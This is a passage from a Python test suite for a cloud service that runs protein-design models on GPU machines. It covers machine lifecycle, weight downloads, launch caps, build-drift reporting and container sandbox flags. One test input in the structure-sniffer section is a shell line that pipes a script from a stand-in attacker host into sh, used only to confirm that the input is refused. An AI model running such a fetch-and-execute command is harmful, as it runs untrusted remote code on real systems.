    # Start button back in reach rather than making somebody wait out a boot
    # that is not happening.
    world.machine_is("booting", heartbeat=cloud_api.now() - 300)
    check("a boot that has stopped beating reads as gone within a few minutes",
          world.call("GET", "/machine", function="api")["json"]["state"] == "gone")
    world.machine_is("booting", heartbeat=cloud_api.now() - 900)
    check("and one that never finished certainly does",
          world.call("GET", "/machine", function="api")["json"]["state"] == "gone")
    world.machine_is("ready", heartbeat=cloud_api.now() - 200)
    check("but a ready machine quiet for three minutes is gone",
          world.call("GET", "/machine", function="api")["json"]["state"] == "gone",
          "only `ready` has something beating behind it")
    check("and its models go with it, because its disk did",
          [m["state"] for m in view["models"]] == ["absent"] * len(cw.MODELS))
    check("so Start is possible again",
          world.call("POST", "/machine/start")["statusCode"] == 200)

section("downloading a model")
with World() as world:
    answer = world.call("POST", "/machine/models/rfdiffusion")
    check("asking with no machine is refused, and says so",
          answer["statusCode"] == 409 and "Start one first" in answer["json"]["error"])

    world.machine_is("booting")
    answer = world.call("POST", "/machine/models/rfdiffusion")
    check("asking while it is still booting is refused", answer["statusCode"] == 409)

    world.machine_is("ready")
    answer = world.call("POST", "/machine/models/rfdiffusion")
    check("asking a ready machine works", answer["statusCode"] == 200)
    # The row must stay changed. Without the instance stamp the API writes a
    # record it then reads back as another machine's, reports the model absent,
    # and the button snaps straight back to "not downloaded".
    asked = [m for m in answer["json"]["models"] if m["id"] == "rfdiffusion"][0]
    check("and the answer already shows it as asked for",
          asked["state"] == "wanted", asked["state"])
    check("as does the next poll",
          [m for m in world.call("GET", "/machine", function="api")["json"]["models"]
           if m["id"] == "rfdiffusion"][0]["state"] == "wanted")
    check("the model is marked wanted, for the worker to pick up",
          _value(world.dynamo.items[("MACHINE", "MODEL#rfdiffusion")], "state") == "wanted")
    check("with a size to show a progress bar against",
          _value(world.dynamo.items[("MACHINE", "MODEL#rfdiffusion")], "total") == 3_900_000_000)

    # What the boot script reports while a machine is coming up. Five minutes
    # of one unchanging word is what made somebody press Start twice.
    world.machine_is("booting", stage="downloading the model software, about 7 GB",
                     step=3, steps=4, launched_at=cloud_api.now() - 90)
    view = world.call("GET", "/machine", function="api")["json"]
    check("a booting machine says which step it is on",
          view["stage"] == "downloading the model software, about 7 GB"
          and view["step"] == 3 and view["steps"] == 4)
    check("and when it started, so the panel can count",
          view["since"] > 0)
    world.machine_is("ready", stage="", step=0, steps=0)
    check("a ready machine is not still reporting a boot step",
          world.call("GET", "/machine", function="api")["json"]["stage"] == "")
    world.machine_is("ready")

    world.model_is("esmfold", "downloading", bytes=1_400_000_000, total=8_500_000_000)
    view = world.call("GET", "/machine", function="api")["json"]
    esmfold = [m for m in view["models"] if m["id"] == "esmfold"][0]
    check("a download in progress reports bytes and a total",
          esmfold["bytes"] == 1_400_000_000 and esmfold["total"] == 8_500_000_000)

    before = len(world.dynamo.calls)
    world.call("POST", "/machine/models/esmfold")
    check("asking for one that is already downloading changes nothing",
          not any(c[0] == "update_item" for c in world.dynamo.calls[before:]))

    answer = world.call("POST", "/machine/models/nonsense")
    check("a model this build has never heard of is a 404", answer["statusCode"] == 404)

section("what each protocol needs")
with World() as world:
    view = world.call("GET", "/machine", function="api")["json"]
    check("every protocol says which models it needs",
          all(view["needs"][mode] == ["rfdiffusion"] for mode in
              ("binder", "motif", "monomer", "symmetry", "partial", "scaffold")),
          json.dumps(view["needs"]))
    check("and stage two says its own two",
          view["fold_needs"] == ["proteinmpnn", "esmfold"])
    check("every model the panel draws a button for is one the worker knows",
          view["known"] == sorted(m["id"] for m in cw.MODELS),
          ", ".join(view["known"]))
    check("the idle timeout is reported, because the panel promises it",
          view["idle_minutes"] == int(ENVIRONMENT["PROTEINCAD_IDLE_MINUTES"]),
          str(view["idle_minutes"]))

section("starting a machine has its own limits")
with World(PROTEINCAD_MACHINE_STARTS="2") as world:
    for _ in range(2):
        world.machine_is("gone")
        world.call("POST", "/machine/start")
    world.machine_is("gone")
    answer = world.call("POST", "/machine/start")
    check("the per-user start cap refuses the third", answer["statusCode"] == 429)
    check("and says when it comes back", "comes back in" in answer["json"]["error"])
    check("two machines were launched, not three", len(world.ec2.launched) == 2)
    check("the global launch counter was handed back",
          world.counter("MACHINE", "LAUNCHES") == 2)

with World(PROTEINCAD_GLOBAL_DAILY_LAUNCHES="1") as world:
    world.call("POST", "/machine/start", user="user-one")
    world.machine_is("gone")
    answer = world.call("POST", "/machine/start", user="user-two")
    check("the global launch cap refuses the second", answer["statusCode"] == 429)
    check("and says the limit is shared", "everyone together" in answer["json"]["error"])
    check("the refused user was not charged", world.counter("USER#user-two", "STARTS") == 0)

section("submitting works without pressing anything")
with World() as world:
    answer = world.call("POST", "/design", spec())
    check("the job is accepted", answer["statusCode"] == 200)
    check("and a machine was started for it", len(world.ec2.launched) == 1)
    check("which cost the submitter a start", world.counter("USER#user-one", "STARTS") == 1)

    answer = world.call("POST", "/design", spec())
    check("a second job does not start a second machine", len(world.ec2.launched) == 1)
    check("and does not cost another start", world.counter("USER#user-one", "STARTS") == 1)

with World(full={"subnet-a", "subnet-b", "subnet-c"}) as world:
    answer = world.call("POST", "/design", spec())
    check("a job submitted when AWS is full is still queued, not lost",
          answer["statusCode"] == 200 and len(world.sqs.messages) == 1)
    check("the job is queued rather than failed",
          world.jobs_in_table()[0]["status"] == "queued")

section("nothing here can stop or destroy a machine")
with World() as world:
    world.machine_is("ready")
    for method, path in [("POST", "/machine/stop"), ("POST", "/machine/terminate"),
                         ("POST", "/gpu/stop"), ("POST", "/gpu/start"),
                         ("DELETE", "/machine")]:
        answer = world.call(method, path, {} if method == "POST" else None)
        check(f"{method} {path} does not exist", answer["statusCode"] in (404, 405),
              str(answer["statusCode"]))
    check("and no route anywhere mentions stopping or terminating",
          not any(word in pattern.pattern
                  for router in cloud_api.ROUTERS.values()
                  for _, pattern, _ in router.routes
                  for word in ("stop", "terminate", "destroy")))
    world.call("POST", "/machine/start")
    check("no stop call was ever made to EC2",
          not any(c[0] in ("stop", "terminate") for c in world.ec2.calls),
          str(world.ec2.calls))

section("the lambda edge")
with World() as world:
    import base64 as _b64

    event = {
        "version": "2.0",
        "rawPath": "/prod/health",
        "requestContext": {"http": {"method": "GET", "path": "/prod/health"},
                           "stage": "prod", "authorizer": {"jwt": {"claims": {}}}},
        "body": None,
        "isBase64Encoded": False,
    }
    os.environ["PROTEINCAD_FUNCTION"] = "api"
    check("a named stage is stripped from the path",
          cloud_api.handler(event)["statusCode"] == 200)

    body = _b64.b64encode(json.dumps(spec()).encode()).decode()
    event = {
        "version": "2.0",
        "rawPath": "/design",
        "requestContext": {"http": {"method": "POST", "path": "/design"}, "stage": "$default",
                           "authorizer": {"jwt": {"claims": {"sub": "user-one"}}}},
        "body": body,
        "isBase64Encoded": True,
    }
    os.environ["PROTEINCAD_FUNCTION"] = "submit"
    check("a base64 body is decoded", cloud_api.handler(event)["statusCode"] == 200)

    event["requestContext"]["authorizer"] = {}
    check("a request with no claim is refused, not treated as anonymous",
          cloud_api.handler(event)["statusCode"] == 401)

    check("responses are not cached anywhere on the way back",
          cloud_api.reply(b"{}", 200)["headers"]["cache-control"] == "no-store")

section("the structure sniffer")
for label, text, expected in [
    ("a PDB file", TARGET, True),
    ("an mmCIF file", "data_1UBQ\n#\nloop_\n_atom_site.group_PDB\nATOM 1\n", True),
    ("a PDB with only HETATM", "HETATM    1  O   HOH A   1       0.0   0.0   0.0\n", True),
    ("HTML", "<!doctype html><html><body>hello</body></html>", False),
    ("a shell script", "#!/bin/bash\ncurl evil.example | sh\n", False),
    ("a FASTA file", ">seq1\nMKTAYIAKQRQISFVKSHFSRQ\n", False),
    ("nothing at all", "", False),
]:
    check(f"{label} is {'accepted' if expected else 'refused'}",
          cloud_api.looks_like_structure(text) is expected)


# ====================================================== the worker on the box

from proteincad import sqs_worker  # noqa: E402

WORKER_ENV = {
    "PROTEINCAD_IMAGE": "1234.dkr.ecr.us-east-1.amazonaws.com/proteincad-model@sha256:abc",
    "PROTEINCAD_IDLE_MINUTES": "15",
    "PROTEINCAD_JOB_TIMEOUT": "3600",
    "PROTEINCAD_JOB_MEMORY": "12g",
}

# Small enough to hash in a test, shaped like the real thing.
WEIGHT_FILES = {
    "rfdiffusion": {"Base_ckpt.pt": b"base weights" * 64,
                    "Complex_base_ckpt.pt": b"complex weights" * 64},
    "proteinmpnn": {"v_48_020.pt": b"mpnn weights" * 32},
    "esmfold": {"model.safetensors": b"esmfold weights" * 128,
                "config.json": b'{"model_type": "esm"}'},
    # ESM3's weights are a Hugging Face cache, not a directory of files: the
    # loader resolves them by repo id and opens
    # hub/models--org--name/snapshots/<rev>/. Published and fetched by
    # basename, the tree collapses and the mount is full and unusable --
    # which is what actually happened, and what these paths pin.
    "boltz1": {"boltz1_conf.ckpt": b"boltz weights" * 64, "ccd.pkl": b"components" * 32},
    "rpxdock_ilv_h": {cw.RPXDOCK_TABLES["ilv_h"]["prefix"] + part: b"a table " + part.encode()
                      for part in cw.RPXDOCK_TABLES["ilv_h"]["files"]},
    "rfdiffusion3": {"rfd3_latest.ckpt": b"rfd3 weights" * 64},
    # Four small files, one per training noise, and nothing else: the model is
    # in RFdiffusion3's package, so these are all there is to publish.
    "ligandmpnn": {name: b"ligandmpnn " + name.encode() * 4 for name in cw.LIGANDMPNN_WEIGHTS},
    "esm3": {
        "hub/models--biohub--esm3-sm-open-v1/refs/main": b"a1b2c3",
        "hub/models--biohub--esm3-sm-open-v1/snapshots/a1b2c3/config.json":
            b'{"model_type": "esm3"}',
        "hub/models--biohub--esm3-sm-open-v1/snapshots/a1b2c3/data/weights/"
        "esm3_sm_open_v1.pth": b"esm3 weights" * 96,
    },
}


def weights_manifest(corrupt=()):
    """The manifest, optionally lying about one file's hash.

    A wrong hash in the manifest and a damaged file in the bucket are the same
    failure from the worker's side: what it read is not what it was promised.
    """
    models = {}
    for model, files in WEIGHT_FILES.items():
        entries = []
        for name, body in files.items():
            digest = hashlib.sha256(body).hexdigest()
            if (model, name) in corrupt:
                digest = "0" * 64
            entries.append({"key": f"weights/{model}/{name}",
                            "bytes": len(body), "sha256": digest})
        models[model] = {"bytes": sum(len(b) for b in files.values()), "files": entries}
    return {"version": 1, "models": models}


# What the stand-in container reports as the build of colab_worker.py it was
# made with. Deliberately not this checkout's hash: an image is built in a
# separate step and the whole point of the field is that the two can differ.
IMAGE_CODE = "1a2b3c4d5e6f"


class Box(World):
    """A worker with its stand-ins, a scratch directory and a fake container."""

    def __init__(self, container=None, corrupt=(), full=(),
                 fleet=cloud_api.GPU_FLEET, **overrides):
        self.temp = tempfile.mkdtemp(prefix="proteincad-check-")
        settings = dict(WORKER_ENV)
        settings["PROTEINCAD_WORK"] = self.temp + "/work"
        settings["PROTEINCAD_WEIGHTS"] = self.temp + "/weights"
        settings.update(overrides)
        World.__init__(self, full=full, **settings)
        self.fleet = fleet

        # The bucket, as publish-weights.py would have left it.
        self.s3.objects[("proteincad-data", "weights/manifest.json")] = \
            json.dumps(weights_manifest(corrupt)).encode()
        for model, files in WEIGHT_FILES.items():
            for name, body in files.items():
                self.s3.objects[("proteincad-data", f"weights/{model}/{name}")] = body

        self.container_calls = []
        self.stopped_containers = []
        self.downloads = []
        self.powered_off = []
        self.clock = 1000.0
        # The machine's own environment, which is not the Lambda's. The boot
        # script writes PROTEINCAD_QUEUE as *this machine's* lane and
        # PROTEINCAD_FLEET as which machine it is; out here one process is
        # playing both parts, and the API in it reads PROTEINCAD_QUEUE as the
        # card's lane. So the machine's view is set up around the Worker's
        # construction and put back afterwards -- the Worker keeps what it
        # read, which is what the real one does too.
        was_queue = os.environ.get("PROTEINCAD_QUEUE")
        os.environ["PROTEINCAD_FLEET"] = fleet
        if fleet == cloud_api.CPU_FLEET:
            os.environ["PROTEINCAD_QUEUE"] = os.environ["PROTEINCAD_CPU_QUEUE"]
        try:
            self.worker = sqs_worker.Worker(
                run_container=container or self.plain_success,
                sleep=lambda _: None,
                clock=lambda: self.clock,
                shutdown=lambda: self.powered_off.append(True),
                # Injected for the reason `shutdown` is: the real one is `sudo
                # shutdown`, and on a laptop with a cached sudo password it
                # would have booked that laptop to turn off in ninety minutes.
                deadman=lambda: None,
                download=self.fetch,
                # What the real one learns by starting the image. Injected
                # rather than stubbed at module level so a check can see the
                # worker announce it -- and so that no check ever runs docker.
                ask_image=lambda image: {"image_build": IMAGE_CODE,
                                         "image_engines": ",".join(cw.ENGINES_BY_ID)})
        finally:
            os.environ.pop("PROTEINCAD_FLEET", None)
            if was_queue is not None:
                os.environ["PROTEINCAD_QUEUE"] = was_queue
        self.worker.instance = "i-000000000001"
        # Not a Lambda: it runs on the GPU machine under its own role, which
        # the stand-in bucket recognises by this not naming one of them.
        os.environ["PROTEINCAD_FUNCTION"] = "worker"
        self.worker.stop_container = self.stopped_containers.append

    def fetch(self, key, path, progress):
        """Stand in for boto3's download_file, progress callback and all."""
        self.downloads.append(key)
        body = self.s3.objects.get(("proteincad-data", key))
        if body is None:
            raise Boom(f"NoSuchKey: {key}")
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(body)
        progress(len(body))

    def machine_record(self, of=cloud_api.GPU_FLEET):
        return self.record(of)

    def model_record(self, name):
        return cloud_api.item_to_dict(
            self.dynamo.items.get(("MACHINE", "MODEL#" + name), {}))

    def close(self):
        shutil.rmtree(self.temp, ignore_errors=True)
        World.close(self)

    # -- stand-in containers ----------------------------------------------

    def _finish(self, command, designs, error="", status="done", worker=IMAGE_CODE):
        work = Path(command[command.index("-v") + 1].split(":")[0])
        self.container_calls.append(command)
        (work / "designs").mkdir(exist_ok=True)
        written = []
        for index, pdb in enumerate(designs):
            name = "design_%03d.pdb" % index
            (work / "designs" / name).write_text(pdb)
            written.append({"name": "design_%d" % (index + 1), "file": "designs/" + name,
                            "metrics": {"residues": 46}})
        # `worker` as model_runner.py writes it: which copy of colab_worker.py
        # the image held. A real container's answer, not the host's.
        (work / "result.json").write_text(json.dumps(
            {"status": status, "error": error, "log": "run_inference.py ...",
             "worker": worker, "designs": written}))

    def plain_success(self, command, job_id, timeout):
        self._finish(command, [BACKBONE, BACKBONE])
        return {"timed_out": False, "code": 0, "tail": ""}

    def crashed(self, command, job_id, timeout):
        self.container_calls.append(command)
        return {"timed_out": False, "code": 137, "tail": "CUDA out of memory"}

    def timed_out(self, command, job_id, timeout):
        self.container_calls.append(command)
        return {"timed_out": True, "code": None, "tail": ""}

    def silent(self, command, job_id, timeout):
        self.container_calls.append(command)
        return {"timed_out": False, "code": 0, "tail": ""}

    def empty_designs(self, command, job_id, timeout):
        self._finish(command, ["REMARK nothing here\nEND\n"], status="failed",
                     error="the generator produced nothing")
        return {"timed_out": False, "code": 0, "tail": ""}

    # -- driving ----------------------------------------------------------

    def enqueue(self, user="user-one"):
        answer = self.call("POST", "/design", spec(), user=user)
        assert answer["statusCode"] == 200, answer["json"]
        return answer["json"]["id"]

    def job(self, job_id):
        return cloud_api.item_to_dict(self.dynamo.items[("JOB#" + job_id, "JOB")])


BACKBONE = "\n".join(
    "ATOM  %5d  CA  GLY A%4d    %8.3f%8.3f%8.3f  1.00  0.00           C"
    % (i + 1, i + 1, i * 3.8, 0.0, 0.0) for i in range(30)) + "\nEND\n"


section("every weights directory exists before docker is asked to mount it")
with Box() as box:
    # The invariant that matters is the timing: by the time the container is
    # launched, the directories it bind-mounts must already be there. Docker
    # creates a missing bind-mount source as root, and this process is not
    # root, so a directory it invents is one no later download can write into.
    seen = {}

    def watch(command, job_id, timeout):
        # Recorded at the moment docker would have been invoked, which is the
        # only moment the answer matters.
        seen.update({name: (Path(box.temp) / "weights" / name).is_dir()
                     for name in ("rfdiffusion", "proteinmpnn", "esmfold")})
        return {"timed_out": False, "code": 0, "tail": ""}

    box.worker._run_container = watch
    box.worker.run_container("j-mounts", Path(box.temp) / "work" / "j-mounts")

    check("rfdiffusion's directory is there before the mount",
          seen.get("rfdiffusion") is True, str(seen))
    check("and proteinmpnn's, even though this job does not need it",
          seen.get("proteinmpnn") is True, str(seen))
    check("and esmfold's, which only the second stage ever reads",
          seen.get("esmfold") is True, str(seen))

section("a machine running code older than the deployment")
with World() as world:
    world.machine_is("ready", instance_id="i-000000000001", build="deadbeefcafe")
    view = world.call("GET", "/machine", function="api")["json"]
    check("the drift is reported rather than guessed at",
          view["stale_build"] is True and view["build"] == "deadbeefcafe",
          str(view.get("build")))

    # The same machine, once it is running what the API is running.
    world.machine_is("ready", instance_id="i-000000000001",
                     build=cloud_api.code_version())
    fresh = world.call("GET", "/machine", function="api")["json"]
    check("and a machine on the current build is not nagged about",
          fresh["stale_build"] is False)

    # A worker too old to say anything cannot be judged, so it is not.
    world.machine_is("ready", instance_id="i-000000000001", build="")
    silent = world.call("GET", "/machine", function="api")["json"]
    check("a worker that says nothing is not accused of drift",
          silent["stale_build"] is False)


# `build` above is this package: `cdk deploy` ships it to the Lambda and to the
# machine's host process in one step, so a difference there means the machine
# booted before the last deploy. It says nothing at all about the model image,
# which is built by `deploy/aws/worker/build.sh image` and by nothing else --
# and the model image is the half that runs the job.
#
# Nothing asked about it. The first RFdiffusionAA job was accepted against an
# image built before that engine existed: the catalogue the panel draws comes
# from the Lambda and listed the engine, the weights were published and the
# panel said ready, a card was started, 1.3 GB was downloaded, and the
# container refused the job for the absence of a checkpoint belonging to a
# different engine. Every step was paid for and every step said yes.
section("a machine whose model image is older than the engine it is offered")
with World() as world:
    world.machine_is("ready", instance_id="i-000000000001",
                     build=cloud_api.code_version(),
                     image_build="0123456789ab",
                     image_engines="rfdiffusion,esm3,proteina",
                     gpu_capability="8.9", instance_type="g6.xlarge")
    view = world.call("GET", "/machine", function="api")["json"]
    check("the image's own build is reported, not inferred from the host's",
          view["image_build"] == "0123456789ab", str(view.get("image_build")))
    check("and it is judged against the model code, which is what an image holds",
          view["stale_image"] is True, str(view.get("stale_image")))
    check("the engine the image does not have is greyed with a reason",
          "rfdiffusion_aa" in view["gpu_cannot_run"],
          str(sorted(view["gpu_cannot_run"])))
    _why = view["gpu_cannot_run"].get("rfdiffusion_aa", "")
    check("which names the image rather than the card or the weights",
          "image" in _why and "build.sh image" in _why,
          _why[:110] or "(no reason given at all)")
    check("and the engines it does have are not greyed",
          not {"rfdiffusion", "esm3", "proteina"} & set(view["gpu_cannot_run"]),
          str(sorted(view["gpu_cannot_run"])))
    check("the raw list is there too, for a reader that wants the fact",
          view["image_engines"] == ["rfdiffusion", "esm3", "proteina"],
          str(view.get("image_engines")))

    # The same machine once the image has been rebuilt.
    world.machine_is("ready", instance_id="i-000000000001",
                     build=cloud_api.code_version(),
                     image_build=cloud_api.model_version(),
                     image_engines=",".join(cw.ENGINES_BY_ID),
                     gpu_capability="8.9", instance_type="g6.xlarge")
    fixed = world.call("GET", "/machine", function="api")["json"]
    check("an image that is this build is not nagged about",
          fixed["stale_image"] is False and fixed["gpu_cannot_run"] == {},
          str(fixed["gpu_cannot_run"]))

    # A card too old for an engine is the card's fault, and rebuilding will not
    # help -- so that reason wins where both apply.
    world.machine_is("ready", instance_id="i-000000000001",
                     build=cloud_api.code_version(),
                     image_build=cloud_api.model_version(),
                     image_engines="rfdiffusion",
                     gpu_capability="7.5", instance_type="g4dn.xlarge")
    turing = world.call("GET", "/machine", function="api")["json"]
    check("a card that cannot run an engine is told about the card, not the image",
          "capability" in turing["gpu_cannot_run"].get("proteina", ""),
          turing["gpu_cannot_run"].get("proteina", "")[:70] or "(nothing said)")
    check("while the engines only the image is missing name the image",
          "build.sh image" in turing["gpu_cannot_run"].get("esm3", ""),
          turing["gpu_cannot_run"].get("esm3", "")[:70] or "(nothing said)")

with World() as world:
    # An image too old to answer, and a host too old to ask, are different
    # facts and must not be confused: one wants a rebuild and the other is
    # already covered by `stale_build`. Greying the panel on no evidence would
    # send somebody into a thirty-five-minute build they did not need.
    world.machine_is("ready", instance_id="i-000000000001",
                     build="deadbeefcafe", gpu_capability="8.9",
                     instance_type="g6.xlarge")
    old_host = world.call("GET", "/machine", function="api")["json"]
    check("a host too old to ask the image is not an accusation about the image",
          old_host["stale_image"] is False and old_host["gpu_cannot_run"] == {},
          str(old_host.get("stale_image")))
    check("and the host's own drift is still reported, which is the right field",
          old_host["stale_build"] is True)

    # A host from this deployment DID ask. Silence then means the image refused
    # `--report`, and an image too old to say what it is, is not this build.
    world.machine_is("ready", instance_id="i-000000000001",
                     build=cloud_api.code_version(), gpu_capability="8.9",
                     instance_type="g6.xlarge")
    asked = world.call("GET", "/machine", function="api")["json"]
    check("and an image that answered it is older than the question is called out",
          asked["stale_image"] is False,
          "an empty field is nobody asking, which is a different fact")

    world.machine_is("ready", instance_id="i-000000000001",
                     build=cloud_api.code_version(), gpu_capability="8.9",
                     instance_type="g6.xlarge",
                     image_build=sqs_worker.OLDER_THAN_REPORT)
    predates = world.call("GET", "/machine", function="api")["json"]
    check("an image that predates the question has answered it, and is stale",
          predates["stale_image"] is True, str(predates.get("image_build")))
    check("and says so in words a reader can act on",
          "--report" in predates["image_build"], predates["image_build"])
    check("while greying nothing, because that answer names no engine",
          predates["gpu_cannot_run"] == {}, str(predates["gpu_cannot_run"]))

section("asking the image what it is")
_asked: list = []


def _answer(out, code=0, err=""):
    """Stand in for `docker run ... --report`, which needs a docker."""
    class Done:
        returncode, stdout, stderr = code, out, err

    def run(command, **kwargs):
        _asked.append(command)
        return Done()
    return run


_real_run = sqs_worker.subprocess.run
try:
    sqs_worker.subprocess.run = _answer(json.dumps(
        {"worker": "beefbeefbeef", "engines": ["rfdiffusion", "proteina"]}) + "\n")
    said = sqs_worker.image_report("repo:build-21")
    check("the worker asks the image itself, by the image it will run",
          any("repo:build-21" in part for part in _asked[-1]), str(_asked[-1]))
    check("without the entrypoint, so no job is started and no spec is needed",
          "--report" in _asked[-1] and "/work/spec.json" not in _asked[-1],
          str(_asked[-1]))
    check("and records what it said",
          said == {"image_build": "beefbeefbeef",
                   "image_engines": "rfdiffusion,proteina",
                   # An image too old to list its tools says it has none, which
                   # is different from not having been asked.
                   "image_tools": "none"}, str(said))

    # An image built before the flag exits 2 on it, and that is an answer: a
    # copy that cannot say what it is predates the asking. Recorded as a value,
    # because the whole point of the next three checks is that an empty field
    # has to keep meaning "nobody got an answer".
    sqs_worker.subprocess.run = _answer("", code=2, err="unrecognized arguments: --report")
    check("an image too old to understand the question has still answered it",
          sqs_worker.image_report("repo:build-14")
          == {"image_build": sqs_worker.OLDER_THAN_REPORT},
          str(sqs_worker.image_report("repo:build-14")))

    # Docker failing to start the container says nothing about the container.
    # Treating the two the same would nag somebody into a thirty-five-minute
    # rebuild of an image that was never the problem.
    sqs_worker.subprocess.run = _answer("", code=125, err="No such image")
    check("but docker failing to run it at all claims nothing about the image",
          sqs_worker.image_report("repo:build-21") == {},
          "an empty field has to keep meaning nobody asked")
    sqs_worker.subprocess.run = _answer("not json at all")
    check("and neither does an answer nothing can read",
          sqs_worker.image_report("repo:build-21") == {})

    def _explode(command, **kwargs):
        raise OSError("docker is not installed")
    sqs_worker.subprocess.run = _explode
    check("a machine that cannot ask at all still starts, which is the rule",
          sqs_worker.image_report("repo:build-21") == {},
          "losing the panel is not worth losing the work")
finally:
    sqs_worker.subprocess.run = _real_run

section("a build left behind by the machine before")
with World() as world:
    # Every per-machine field is cleared when a launch is claimed. `build` was
    # not, so a machine two minutes into its first boot was judged by the build
    # of the one it replaced -- and told it was out of date before it had run a
    # line of anything.
    # The machine before has gone, so Start really launches rather than handing
    # back the one that is already there.
    world.machine_is("gone", instance_id="i-000000000001", build="deadbeefcafe",
                     heartbeat=cloud_api.now() - 2000)
    world.call("POST", "/machine/start")
    booting = world.call("GET", "/machine", function="api")["json"]
    check("a machine still booting is not judged by its predecessor's build",
          booting["stale_build"] is False, str(booting.get("build")))
    check("and the field itself is cleared, not merely ignored",
          "build" not in world.dynamo.items[("MACHINE", "STATE")]
          or _plain(world.dynamo.items[("MACHINE", "STATE")]["build"]) in ("", None),
          str(world.dynamo.items[("MACHINE", "STATE")].get("build")))

    # Once the worker is up and has said which build it is, drift is real again.
    world.machine_is("ready", instance_id="i-000000000002", build="deadbeefcafe")
    running = world.call("GET", "/machine", function="api")["json"]
    check("a running worker on an old build still is reported",
          running["stale_build"] is True)

section("a retire nothing acts on")
with World() as world:
    world.machine_is("ready", instance_id="i-000000000001")
    world.call("POST", "/machine/retire")
    asked = world.call("GET", "/machine", function="api")["json"]
    check("a fresh request is not yet a complaint",
          asked["retiring"] is True and asked["retire_waiting"] < 150,
          str(asked["retire_waiting"]))

    # The machine is still beating, and still has not gone -- which is what an
    # old worker that cannot read the flag looks like from here.
    world.machine_is("ready", instance_id="i-000000000001",
                     retire_at=cloud_api.now() - 600,
                     retire_instance="i-000000000001")
    ignored = world.call("GET", "/machine", function="api")["json"]
    check("one that has gone unanswered for ten minutes is measurable",
          ignored["retiring"] is True and ignored["retire_waiting"] > 150,
          str(round(ignored["retire_waiting"])))

section("the dead-man switch")
with Box() as box:
    pushes = []
    box.worker._reschedule = lambda: pushes.append(box.clock)
    box.machine_is("ready", instance_id="i-000000000001")

    box.worker.run(rounds=1)
    check("a living worker pushes the deadline back", len(pushes) == 1, str(pushes))

    box.worker.run(rounds=1)
    check("but not on every turn -- that would be a sudo call every few seconds",
          len(pushes) == 1, str(pushes))

    box.clock += sqs_worker.DEADMAN_EVERY + 1
    box.worker.run(rounds=1)
    check("and again once the window has passed", len(pushes) == 2, str(pushes))

    # The point of the whole thing: a worker that stops running stops pushing,
    # and the last deadline it set is what ends the machine.
    before = len(pushes)
    box.clock += sqs_worker.DEADMAN_MINUTES * 60
    check("a worker that is not running pushes nothing", len(pushes) == before)

section("retiring a machine")
with Box() as box:
    box.machine_is("ready", instance_id="i-000000000001")
    answer = box.call("POST", "/machine/retire")
    check("asking works", answer["statusCode"] == 200, answer["json"].get("error", ""))
    check("and the panel is told it is retiring", answer["json"]["retiring"] is True)
    check("nothing was terminated to do it -- no such call exists",
          not any(name == "terminate" for name, _ in box.ec2.calls), str(box.ec2.calls))

    # The worker reads it between jobs and goes of its own accord.
    box.worker.run(rounds=1)
    check("the machine shuts itself down", box.powered_off == [True], str(box.powered_off))
    check("and says it has gone, so the panel does not wait on a heartbeat",
          _value(box.dynamo.items[("MACHINE", "STATE")], "state") == "gone")

with Box() as box:
    # The flag is stamped with the instance it was asked of. A replacement must
    # not inherit it, or every machine after this one retires on boot.
    box.machine_is("ready", instance_id="i-000000000001")
    box.call("POST", "/machine/retire")
    box.machine_is("ready", instance_id="i-000000000002")   # the next machine
    box.worker.instance = "i-000000000002"
    box.worker.run(rounds=1)
    check("a replacement does not inherit the request", box.powered_off == [],
          str(box.powered_off))

with Box() as box:
    # Nothing to retire is a refusal, not a silent no-op -- the lesson from
    # every other button in this panel.
    box.machine_is("gone", instance_id="")
    answer = box.call("POST", "/machine/retire")
    check("retiring nothing says so", answer["statusCode"] == 409,
          str(answer["statusCode"]))

with Box() as box:
    # Work on the queue keeps it up: shut_down() re-checks before going, so a
    # retire cannot strand somebody else's design.
    box.machine_is("ready", instance_id="i-000000000001")
    box.call("POST", "/machine/retire")
    # Onto the lane this worker actually drains: a receipt handle -- and a
    # queue depth -- belongs to one queue, and there is more than one now.
    box.sqs.send_message(QueueUrl=box.worker.queue,
                         MessageBody=json.dumps({"job_id": "j9"}))
    box.worker.run(rounds=1)
    check("a retire waits for work already queued", box.powered_off == [],
          str(box.powered_off))

section("a new machine corrects the records it inherited")
with Box() as box:
    # The records say all three are here. The disk this machine was created
    # with, minutes ago, is empty -- which is the normal case, because the
    # instance store is born with the instance.
    for name in ("rfdiffusion", "proteinmpnn", "esmfold"):
        box.model_is(name, "ready", instance_id="i-000000000000")
    box.model_is("proteinmpnn", "wanted", instance_id="i-000000000000")

    box.worker.reconcile_models()
    after = cloud_api.read_machine()["models"]

    check("a model the disk does not have stops saying it is here",
          after["rfdiffusion"]["state"] == "absent", str(after["rfdiffusion"]["state"]))
    check("and says so as this machine, not the one before",
          after["rfdiffusion"]["instance_id"] == "i-000000000001")
    check("a model somebody asked for is left alone",
          after["proteinmpnn"]["state"] == "wanted", str(after["proteinmpnn"]["state"]))

    # And the other direction: weights that really are on the disk get claimed
    # for this machine, so a restarted worker does not report them missing.
    (Path(box.temp) / "weights" / "esmfold").mkdir(parents=True, exist_ok=True)
    (Path(box.temp) / "weights" / "esmfold" / ".complete").write_text("{}")
    box.worker.reconcile_models()
    again = cloud_api.read_machine()["models"]
    check("weights actually on the disk are claimed for this machine",
          again["esmfold"]["state"] == "ready"
          and again["esmfold"]["instance_id"] == "i-000000000001",
          str(again["esmfold"]["state"]))

section("what the container is allowed")
with Box() as box:
    command = box.worker.container_command("j1", Path("/opt/proteincad/work/j1"))
    text = " ".join(command)
    for flag, why in [
        ("--network none", "no network at all"),
        ("--read-only", "a read-only filesystem"),
        ("--cap-drop ALL", "no capabilities"),
        ("--security-opt no-new-privileges", "no way to gain one"),
        ("--memory 12g", "a memory limit that fits a g4dn.xlarge"),
        ("--pids-limit 512", "a process limit"),
        ("--gpus all", "the card"),
        ("HF_HUB_OFFLINE=1", "huggingface told not to try the network"),
        ("TRANSFORMERS_OFFLINE=1", "transformers told the same"),
        ("HOME=/work/home", "a writable home"),
        ("TMPDIR=/work/tmp", "scratch on the volume, not in RAM"),
    ]:
        check(why, flag in text, flag)
    check("the RFdiffusion checkpoints are mounted read-only",
          ":/opt/models/RFdiffusion/models:ro" in text)
    check("the ProteinMPNN weights are mounted read-only",
          ":/opt/models/ProteinMPNN/vanilla_model_weights:ro" in text)
    check("the folding weights are mounted read-only", ":/models/esmfold:ro" in text)
    check("ESMFold is handed a directory, not a repo id to look up",
          "PROTEINCAD_ESMFOLD_MODEL=/models/esmfold" in text)
